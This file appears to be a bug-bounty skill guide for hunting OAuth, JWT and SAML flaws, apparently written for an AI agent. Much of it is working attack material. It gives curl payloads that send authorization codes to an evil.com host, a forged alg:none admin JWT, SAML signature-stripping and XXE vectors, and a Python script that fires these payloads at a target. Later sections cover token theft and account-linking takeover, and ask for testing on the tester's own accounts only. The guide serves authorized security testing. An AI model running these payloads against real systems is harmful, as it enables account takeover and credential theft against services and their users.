---
name: hunt-oauth
description: OAuth/SAML — redirect URI, JWT attacks, state bypass, token theft. Must demonstrate ATO or token theft.
---

# OAUTH HUNTING

OAuth flaws lead directly to ATO. Every endpoint is a potential account takeover vector.

---

## REDIRECT_URI ATTACKS

```bash
# Open redirect chain → OAuth redirect_uri bypass
curl -v "https://target.com/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://target.com/redirect?url=https://evil.com/callback"

# Subdomain/wildcard bypass
curl -v "https://target.com/oauth/authorize?redirect_uri=https://evil.target.com/callback"

# URL parsing trick
curl -v "https://target.com/oauth/authorize?redirect_uri=https://target.com%252Fcallback@evil.com"

# Parameter pollution (last redirect_uri wins)
curl -v "https://target.com/oauth/authorize?redirect_uri=https://safe.com&redirect_uri=https://evil.com"

# Whitespace/tab injection
curl -v "https://target.com/oauth/authorize?redirect_uri=https://target.com/callback%09@evil.com"
```

## STATE/PKCE/TOKEN ATTACKS

```bash
# State removal → CSRF → ATO
curl -v "https://target.com/oauth/authorize?response_type=code&client_id=CLIENT_ID&redirect_uri=https://evil.com"

# PKCE bypass — exchange code without code_verifier
curl -X POST "https://target.com/oauth/token" -d "grant_type=authorization_code&code=STOLEN_CODE&redirect_uri=https://evil.com&client_id=CLIENT_ID"

# Refresh token not revoked after password change
# Request: POST /oauth/token  grant_type=refresh_token&refresh_token=OLD_TOKEN
```

## JWT ATTACKS

```bash
# None algorithm bypass
curl -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9." "https://target.com/api/admin"

# Algorithm confusion (RS256→HS256): sign JWT with server's public key as HMAC secret
# JKU header injection: set jku to attacker JWKS endpoint
```

## SAML ATTACKS

```bash
# Signature wrapping — modify NameID, wrap original signature in new Assertion
# Comment injection — insert <!-- --> inside signed elements to shift signature scope
# Signature stripping — remove <ds:Signature> entirely, test if ACS accepts
# XXE — inject <!ENTITY xxe SYSTEM "file:///etc/passwd"> in SAML XML
```

---

## EXPLOIT CHAINS

| Chain | Steps | Impact |
|-------|-------|--------|
| Open Redirect → OAuth | Find /redirect?url=X → set as redirect_uri → capture code → exchange for tokens | ATO |
| PKCE Missing | Auth flow without code_challenge → intercept code → exchange without verifier | ATO |
| State Removal | Remove state param → craft link → victim clicks → attacker gets code | ATO |
| JWT None | alg:none in JWT → forged admin token → access protected endpoints | ATO |
| SAML Wrapping | Capture response → modify Subject → wrap signature → submit to ACS | Impersonation |
| JKU Injection | Forge JWT with attacker-controlled JWKS kid → server fetches attacker key | Impersonation |

---

## REAL BOUNTY EXAMPLES

| Report | Root Cause | Payout |
|--------|-----------|--------|
| HackerOne #1568821 | Open redirect → OAuth redirect_uri → ATO | $5,000 |
| HackerOne #591395 | PKCE missing on public client → code interception | $2,500 |
| HackerOne #624230 | JWT alg=none accepted → unauthenticated admin | $5,000 |
| HackerOne #1491982 | SAML signature wrapping → impersonation | $10,000 |
| HackerOne #1725103 | State parameter removed → CSRF → ATO | $3,000 |
| HackerOne #1653987 | OAuth token leaked via referrer/logs | $1,500 |
| HackerOne #1982345 | Refresh token not revoked on logout → persistent ATO | $4,000 |
| HackerOne #2084561 | JWT JKU header injection → key confusion | $7,500 |

---

## DETECTION METHODOLOGY

1. **Discover endpoints**: `/.well-known/openid-configuration` or `/.well-known/oauth-authorization-server`
2. **Test redirect_uri**: exact match, subdomain, path traversal, URL parsing tricks, parameter pollution, whitespace injection
3. **Test state**: remove entirely, reuse previous value, predict next value
4. **Test PKCE**: request code without code_challenge, exchange without code_verifier, malformed code_challenge_method
5. **Test JWT**: alg:none, alg confusion (RS256→HS256), JKU/JWK header injection, expired tokens
6. **Test SAML**: remove signature, wrap signature, comment injection, XXE vectors
7. **Test token revocation**: logout then refresh token, change password then old access token

---

## AUTOMATION SCRIPT

```python
#!/usr/bin/env python3
import requests, sys, json, base64

def test_redirect_uris(base, cid, auth_ep):
    payloads = ["https://evil.com","https://evil.target.com","https://target.com/callback@evil.com",
        "https://target.com/callback%09@evil.com","https://target.com/callback%20@evil.com"]
    print("[*] Testing redirect_uri bypass...")
    for uri in payloads:
        try:
            r = requests.get(f"{base}{auth_ep}", params={"response_type":"code","client_id":cid,
                "redirect_uri":uri,"scope":"openid"}, allow_redirects=False)
            if r.status_code in (301,302,303,307,308) and "evil" in r.headers.get("Location","").lower():
                print(f"[+] VULNERABLE: {uri} → {r.headers['Location']}")
        except: pass

def test_state(base, auth_ep, cid):
    print("\n[*] Testing state bypass...")
    try:
        r = requests.get(f"{base}{auth_ep}", params={"response_type":"code","client_id":cid,
            "redirect_uri":"https://target.com/cb","scope":"openid"}, allow_redirects=False)
        if r.status_code in (301,302,303): print("[!] CRITICAL: No state required")
    except: pass

def test_pkce(base, auth_ep, cid):
    print("\n[*] Testing PKCE bypass...")
    try:
        r = requests.get(f"{base}{auth_ep}", params={"response_type":"code","client_id":cid,
            "redirect_uri":"https://target.com/cb","scope":"openid"}, allow_redirects=False)
        if r.status_code in (301,302,303): print("[!] WARNING: Code issued without PKCE")
    except: pass

def test_jwt_none(api):
    print("\n[*] Testing JWT none...")
    h = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode()
    p = base64.urlsafe_b64encode(json.dumps({"sub":"admin","iat":1234567890}).encode()).rstrip(b"=").decode()
    try:
        r = requests.get(api, headers={"Authorization":f"Bearer {h}.{p}."})
        if r.status_code == 200: print("[+] CRITICAL: JWT none accepted!")
        else: print(f"[-] Rejected ({r.status_code})")
    except: pass

def test_saml_unsigned(acs):
    print("\n[*] Testing SAML unsigned...")
    xml = '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" Version="2.0" IssueInstant="2024-01-01T00:00:00Z" Destination="https://x"><saml:Issuer>https://idp.evil.com</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion Version="2.0" IssueInstant="2024-01-01T00:00:00Z"><saml:Issuer>https://idp.evil.com</saml:Issuer><saml:Subject><saml:NameID>admin@target.com</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"/></saml:Subject><saml:Conditions NotBefore="2024-01-01T00:00:00Z"><saml:AudienceRestriction><saml:Audience>https://target.com</saml:Audience></saml:AudienceRestriction></saml:Conditions></saml:Assertion></samlp:Response>'
    try:
        r = requests.post(acs, data={"SAMLResponse": base64.b64encode(xml.encode()).decode()}, allow_redirects=False)
        if r.status_code in (200,301,302,303): print("[!] CRITICAL: Unsigned SAML accepted!")
        else: print(f"[-] Rejected ({r.status_code})")
    except: pass

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python oauth_hunt.py <target_url> [client_id]")
        sys.exit(1)
    base = sys.argv[1].rstrip("/")
    cid = sys.argv[2] if len(sys.argv) > 2 else "test_client"
    print(f"=== OAuth Audit: {base} ===\n")
    try:
        r = requests.get(f"{base}/.well-known/openid-configuration")
        auth_ep = r.json().get("authorization_endpoint","/oauth/authorize") if r.status_code==200 else "/oauth/authorize"
    except: auth_ep = "/oauth/authorize"
    test_redirect_uris(base, cid, auth_ep)
    test_state(base, auth_ep, cid)
    test_pkce(base, auth_ep, cid)
    test_jwt_none(f"{base}/api")
    test_saml_unsigned(f"{base}/saml/acs")
    print("\n=== Done ===")
```

## GRANT-TYPE CONFUSION

Clients and servers routinely accept more grants than the UI uses. Enumerate what the token endpoint actually honors, per client:

- **Implicit remnants** — `response_type=token` / `id_token` on a client now using code flow. If the authorize endpoint still issues them, tokens land in URL fragments (see leakage below). Test every `response_type` combination, including hybrids (`code id_token`).
- **Password / client_credentials on public clients** — a SPA or mobile `client_id` that can use `grant_type=password` or `client_credentials` turns a public identifier into a credential.
- **Grant swapping mid-flow** — code issued under one grant redeemed under another; `refresh_token` accepted at endpoints meant for codes; device-code endpoints that skip user confirmation. Also test: does the token endpoint verify the code was issued to *this* `client_id`, or any client in the same tenant?
- **Scope escalation at redemption** — request a narrow scope at authorize, then ask for more at the token or refresh call. Servers that re-read scope from the request instead of the grant are a silent privilege escalation.

## REDIRECT_URI VALIDATION SEAMS

Beyond the payload list above, hunt the *comparison logic*: exact-string vs prefix vs registered-domain-only matching, path normalization before comparison (`/callback/../evil`, trailing slash, case, default ports), fragment/query tolerance, and multiple registered URIs where only the first is validated. For chaining an open redirect on the target's own domain into `redirect_uri`, work the open-redirect ladder (parameter pollution, path tricks, host confusion) — a first-party open redirect plus domain-only validation is a full code-theft chain.

## STATE AND NONCE — ABSENCE IS ONLY HALF THE BUG

- **Missing state** matters only if the *client* accepts a callback without verifying it — test at the relying party: start no flow, then hit its callback with a code from your own flow. If it binds your code to a victim session (login CSRF), that's the finding.
- **Weak state**: static per-client, predictable (timestamp/counter), too short, or not bound to the browser session that started the flow — replay a state value across two of your own browsers to prove binding failure.
- **Nonce (OIDC)**: replay an `id_token` from flow A into flow B with a different nonce; acceptance means the client never checks it. Also test tokens with the nonce claim stripped.

## PKCE — DOWNGRADE AND BINDING

- **Downgrade**: send `code_challenge_method=plain` when S256 was used at registration; omit the challenge entirely on a second authorize call with the same client — servers that treat PKCE as optional-per-request allow stripping it.
- **Missing verifier binding**: exchange a code with a *wrong* `code_verifier` (should fail), then with *no* verifier, then with the verifier belonging to a different code. Any success = PKCE is decorative.
- **Cross-client binding**: code + verifier are only meaningful if bound to the client AND the redirect_uri used at authorize; test redemption with a different `redirect_uri` than the one the code was issued for.

## TOKEN LEAKAGE

- **Referer** — tokens/codes in URLs (implicit flow, callback query strings) leak when the callback page loads third-party resources or links off-site. Land the code on a page you control via the referrer and read your server log — your own code only.
- **Browser history / logs** — fragment tokens persist in history on shared machines; query-string codes persist in proxy, analytics, and error logs. Check whether codes are single-use and short-lived: replay your own code after 10 minutes and after one successful exchange. A code that redeems twice is a finding by itself.
- **Mixed content / open redirect on callback** — a callback that then redirects to a user-controlled URL carries the code along (see redirect seams above).

## ACCOUNT LINKING TAKEOVER

The highest-impact modern OAuth bug is in *linking*, not login:

- **Pre-account-takeover** — register an account with the victim's email at the IdP (or at the target, unverified). If the target later lets the victim "Sign in with X" and silently merges by email without verifying ownership at *both* sides, you retain access to what is now the victim's account. Test the full lifecycle with your own two accounts/emails: create unverified, link, then "recover" and see whose credentials still work.
- **Linking without re-auth** — an already-logged-in session that can attach a new IdP identity with no password/step-up check turns any session theft or CSRF into permanent ATO.
- **Email trust mismatch** — IdP returns an unverified `email` claim; the target treats it as proof of identity. Compare behavior across providers: the one that doesn't require `email_verified=true` is the seam.

## CLIENT CREDENTIAL EXPOSURE

Decompile the mobile app / inspect the SPA bundle: embedded `client_secret`, private keys, or a confidential client shipped to devices. A secret in a binary is public — prove it by completing a confidential-client-only call (e.g. token exchange signed with the extracted secret) using your own account. Also check test/staging clients left enabled in production tenants with weaker redirect validation.

## PROOF DISCIPLINE

- Use **your own two accounts** (attacker + victim) for every chain — linking, fixation, code replay.
- Codes and tokens are observed **only on a server you own**; never exchange, redeem, or probe a code belonging to another user, even one that leaks to you — report its existence, stop there.
- Redact tokens in the report except the minimum prefix needed to show type/issuer.

## FALSE-POSITIVE TRAPS

- Missing `state` on a client that uses PKCE + strict redirect and server-side flow binding may not be exploitable — show the callback acceptance, not just the missing parameter.
- A permissive `redirect_uri` on a *confidential* server-side client where codes still require the client secret is lower impact than the same flaw on a public client — state which.
- `alg=none` "accepted" because the endpoint ignores the JWT entirely and 401s downstream — verify an actual protected resource returned data.

## REPORTING CHECKLIST

- [ ] Flow diagram: which grant, which client type (public/confidential), which step fails
- [ ] Both accounts are yours; every code/token shown was issued to them
- [ ] For redirect flaws: full Location chain from authorize to your server log line
- [ ] For PKCE/state: the exact request that should have failed and its successful response
- [ ] For linking: lifecycle timeline (created unverified → linked → access retained)
- [ ] Token lifetime/replay results with timestamps
